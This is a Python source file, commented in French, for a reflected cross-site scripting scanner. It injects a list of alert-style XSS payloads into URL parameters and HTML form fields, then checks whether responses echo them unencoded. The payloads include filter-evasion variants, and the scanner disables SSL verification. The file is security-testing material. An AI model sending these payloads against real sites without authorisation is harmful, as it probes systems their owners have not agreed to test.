"""
Module: xss_scanner.py
Description: Scanner XSS (Cross-Site Scripting) — Reflected XSS.
             Teste deux vecteurs d'injection :
               1. Formulaires HTML (POST et GET)
               2. Paramètres GET dans l'URL (ex: ?search=, ?id=)
             
             Principe de détection :
             On envoie un payload XSS, on regarde si la réponse HTML
             le contient tel quel → le site reflète l'input sans l'encoder → faille.

             FLOW GÉNÉRAL :
             scan(url)
               ├── test_url_params(url)          ← Vecteur 1 : paramètres GET
               │     └── Pour chaque param → injecte payload → vérifie réflexion
               └── fetch_page(url)               ← Télécharge le HTML
                     └── get_all_forms(soup)     ← Extrait les <form>
                           └── submit_form(...)  ← Vecteur 2 : soumet avec payload
                                 └── vérifie réflexion dans la réponse
"""

import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from tool_style import ToolStyle


class XSSScanner:
    def __init__(self):
        self.style = ToolStyle()
        # On se présente comme un navigateur classique pour éviter d'être bloqué
        self.headers = {
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"
        }

        # --- LISTE DE PAYLOADS XSS ---
        # Ces payloads testent différentes manières d'injecter du JavaScript
        # pour contourner les filtres de sécurité courants.
        self.payloads = [
            # 1. Classiques (Scripts simples)
            "<script>alert('XSS')</script>",
            "<script>confirm(1)</script>",

            # 2. Injection via des attributs d'image (Très commun)
            "<img src=x onerror=alert('XSS')>",
            "<img src=\"javascript:alert('XSS');\">",

            # 3. Cassage de contexte (Sortie de guillemets/balises)
            "'> <script>alert('XSS')</script>",
            "\"> <script>alert('XSS')</script>",
            "\" onmouseover=\"alert('XSS')\"",
            "' onfocus='alert(1)' autofocus='",

            # 4. Payloads modernes (SVG & HTML5)
            "<svg/onload=alert('XSS')>",
            "<details open ontoggle=alert('XSS')>",
            "<video><source onerror=\"alert('XSS')\">",
            "<iframe src=\"javascript:alert('XSS')\"></iframe>",

            # 5. Injection via d'autres balises interactives
            "<body onload=alert('XSS')>",
            "<marquee onstart=alert('XSS')>",
            "<input autofocus onfocus=alert('XSS')>",
            "<a href=\"javascript:alert('XSS')\">Cliquez-ici</a>",

            # 6. Obfuscation légère (Contournement de filtres par mots-clés)
            "<sCrIpT>alert('XSS')</sCrIpT>",
            "<scr<script>ipt>alert('XSS')</scr<script>ipt>",
        ]

    # =========================================================================
    # ÉTAPE 0 — RÉCUPÉRATION DE LA PAGE
    # =========================================================================

    def fetch_page(self, url):
        """
        Télécharge le HTML de la page cible.
        Retourne un tuple (response, soup) :
          - response : l'objet HTTP brut (headers, status code, body)
          - soup     : le HTML parsé par BeautifulSoup, prêt à être fouillé
        
        timeout=10 — certains serveurs sont lents.
        verify=False — ignore les erreurs SSL (sites de test souvent mal configurés).
        """
        try:
            res = requests.get(url, headers=self.headers, timeout=10, verify=False)
            # BeautifulSoup parse le HTML brut en arbre navigable (comme un DOM)
            soup = BeautifulSoup(res.content, "html.parser")
            return res, soup
        except requests.exceptions.ConnectionError:
            self.style.notify_error(f"Connexion refusée ou hôte introuvable : {url}")
        except requests.exceptions.Timeout:
            self.style.notify_error(f"Timeout — le serveur ne répond pas : {url}")
        except Exception as e:
            self.style.notify_error(f"Erreur lors de la lecture : {e}")
        return None, None

    # =========================================================================
    # VECTEUR 1 — PARAMÈTRES GET DANS L'URL
    # =========================================================================

    def test_url_params(self, url):
        """
        FLOW :
          URL avec params → urlparse() → parse_qs() → dict de params
          Pour chaque param :
            Pour chaque payload :
              → remplace la valeur du param par le payload
              → reconstruit l'URL avec urlencode() + urlunparse()
              → envoie GET → si payload dans réponse → FAILLE détectée

        Ex: http://site.com/search.php?q=test
          → test_params = {"q": ["<script>alert('XSS')</script>"]}
          → URL testée  = http://site.com/search.php?q=%3Cscript%3E...
        """
        # urlparse() découpe l'URL en composants séparés :
        # scheme="http", netloc="site.com", path="/search.php", query="q=test"
        parsed = urlparse(url)

        # parse_qs() transforme la query string en dictionnaire de listes :
        # "q=test&page=1" → {"q": ["test"], "page": ["1"]}
        params = parse_qs(parsed.query)

        # Si l'URL n'a pas de paramètres GET, rien à tester ici
        if not params:
            return 0

        self.style.notify_info(f"Paramètres GET détectés : {list(params.keys())}")
        vulnerabilities = 0

        for param_name in params:
            for payload in self.payloads:
                # On copie les params originaux pour ne pas modifier l'original
                # puis on remplace UN seul paramètre à la fois par le payload
                test_params = dict(params)
                test_params[param_name] = [payload]

                # urlencode() reconstruit la query string depuis le dictionnaire
                # doseq=True gère les listes (parse_qs retourne des listes de valeurs)
                new_query = urlencode(test_params, doseq=True)

                # urlunparse() recolle tous les morceaux en une URL complète :
                # (scheme, netloc, path, params, query, fragment)
                test_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, new_query, parsed.fragment
                ))

                try:
                    response = requests.get(test_url, headers=self.headers,
                                            timeout=10, verify=False)
                    # DÉTECTION : si le payload est présent tel quel dans le HTML retourné,
                    # le site ne l'a pas encodé/filtré → faille XSS reflétée confirmée
                    if response and payload in response.text:
                        self.style.notify_error("VULNÉRABILITÉ XSS DÉTECTÉE (paramètre GET) !")
                        print(f"    - URL       : {test_url}")
                        print(f"    - Paramètre : {param_name}")
                        print(f"    - Payload   : {payload}")
                        vulnerabilities += 1
                        # On arrête dès qu'une faille est trouvée sur ce paramètre
                        # et on passe au paramètre suivant
                        break
                except:
                    continue

        return vulnerabilities

    # =========================================================================
    # VECTEUR 2 — FORMULAIRES HTML
    # =========================================================================

    def get_all_forms(self, soup):
        """
        Extrait tous les éléments <form> du HTML parsé.
        soup.find_all("form") retourne une liste d'objets Tag BeautifulSoup.
        Chaque Tag représente un formulaire avec ses attributs (action, method)
        et ses champs enfants (<input>, <textarea>...).
        """
        return soup.find_all("form") if soup else []

    def submit_form(self, form, base_url, payload):
        """
        FLOW :
          Lit le formulaire → construit le dict de données → injecte le payload
          dans les champs texte → envoie POST ou GET selon la méthode du form.

        form.get("action") = URL de destination (peut être relative ex: "/search")
        requests.compat.urljoin() construit l'URL absolue depuis une relative :
          urljoin("http://site.com/page", "/search") → "http://site.com/search"
        """
        action     = form.get("action")
        method     = form.get("method", "get").lower()  # GET par défaut si non précisé
        target_url = base_url if not action else requests.compat.urljoin(base_url, action)

        data = {}
        for input_tag in form.find_all("input"):
            # On injecte le payload dans les champs texte/recherche
            if input_tag.get("type") in ["text", "search", None]:
                name = input_tag.get("name")
                if name:
                    data[name] = payload
            else:
                # On conserve les valeurs par défaut pour les autres champs
                # (boutons submit, hidden inputs, checkboxes...)
                # Sans ça le formulaire risque d'être rejeté côté serveur
                name  = input_tag.get("name")
                value = input_tag.get("value", "")
                if name:
                    data[name] = value

        # On inclut aussi les <textarea> (zones de texte multi-lignes)
        # que find_all("input") ne capture pas car c'est une balise différente
        for textarea in form.find_all("textarea"):
            name = textarea.get("name")
            if name:
                data[name] = payload

        try:
            if method == "post":
                return requests.post(target_url, data=data, headers=self.headers,
                                     timeout=10, verify=False)
            else:
                # params= pour GET : les données sont ajoutées dans l'URL (?key=val)
                # data=  pour POST : les données sont dans le corps de la requête
                return requests.get(target_url, params=data, headers=self.headers,
                                    timeout=10, verify=False)
        except:
            return None

    # =========================================================================
    # MOTEUR PRINCIPAL — ORCHESTRATION DES DEUX VECTEURS
    # =========================================================================

    def scan(self, url):
        """
        FLOW COMPLET :
          1. Désactive les warnings SSL
          2. Lance test_url_params() → Vecteur 1
          3. Télécharge la page → fetch_page()
          4. Extrait les formulaires → get_all_forms()
          5. Pour chaque form, teste tous les payloads → submit_form()
          6. Affiche le bilan
        """
        self.style.notify_info(f"Analyse XSS sur : {url}")

        # Désactive les warnings urllib3 liés à verify=False
        # (sinon Python affiche un avertissement à chaque requête HTTPS)
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

        vulnerabilities = 0

        # --- VECTEUR 1 : PARAMÈTRES GET DANS L'URL ---
        self.style.notify_info("Test des paramètres GET dans l'URL...")
        vulnerabilities += self.test_url_params(url)

        # --- VECTEUR 2 : FORMULAIRES HTML ---
        self.style.notify_info("Récupération des formulaires HTML...")
        _, soup = self.fetch_page(url)
        forms   = self.get_all_forms(soup)
        self.style.notify_info(f"{len(forms)} formulaire(s) trouvé(s).")

        for i, form in enumerate(forms, 1):
            self.style.notify_info(f"Test du formulaire #{i}...")

            for payload in self.payloads:
                response = self.submit_form(form, url, payload)

                # DÉTECTION : même principe que le vecteur 1
                # si le payload est retourné brut dans le HTML → site vulnérable
                if response and payload in response.text:
                    self.style.notify_error("VULNÉRABILITÉ XSS DÉTECTÉE (formulaire) !")
                    print(f"    - URL     : {response.url}")
                    print(f"    - Payload : {payload}")
                    vulnerabilities += 1
                    # Un payload suffisant par formulaire, on passe au suivant
                    break

        # --- BILAN FINAL ---
        print()
        if vulnerabilities == 0:
            self.style.notify_success("Aucune vulnérabilité XSS évidente détectée.")
        else:
            self.style.notify_warning(f"Scan terminé : {vulnerabilities} faille(s) détectée(s).")


# =============================================================================
# ZONE DE TEST
# =============================================================================
if __name__ == "__main__":
    scanner = XSSScanner()
    target = input("Entrez l'URL à tester > ").strip()
    if target:
        if not target.startswith("http"):
            target = "http://" + target
        scanner.scan(target)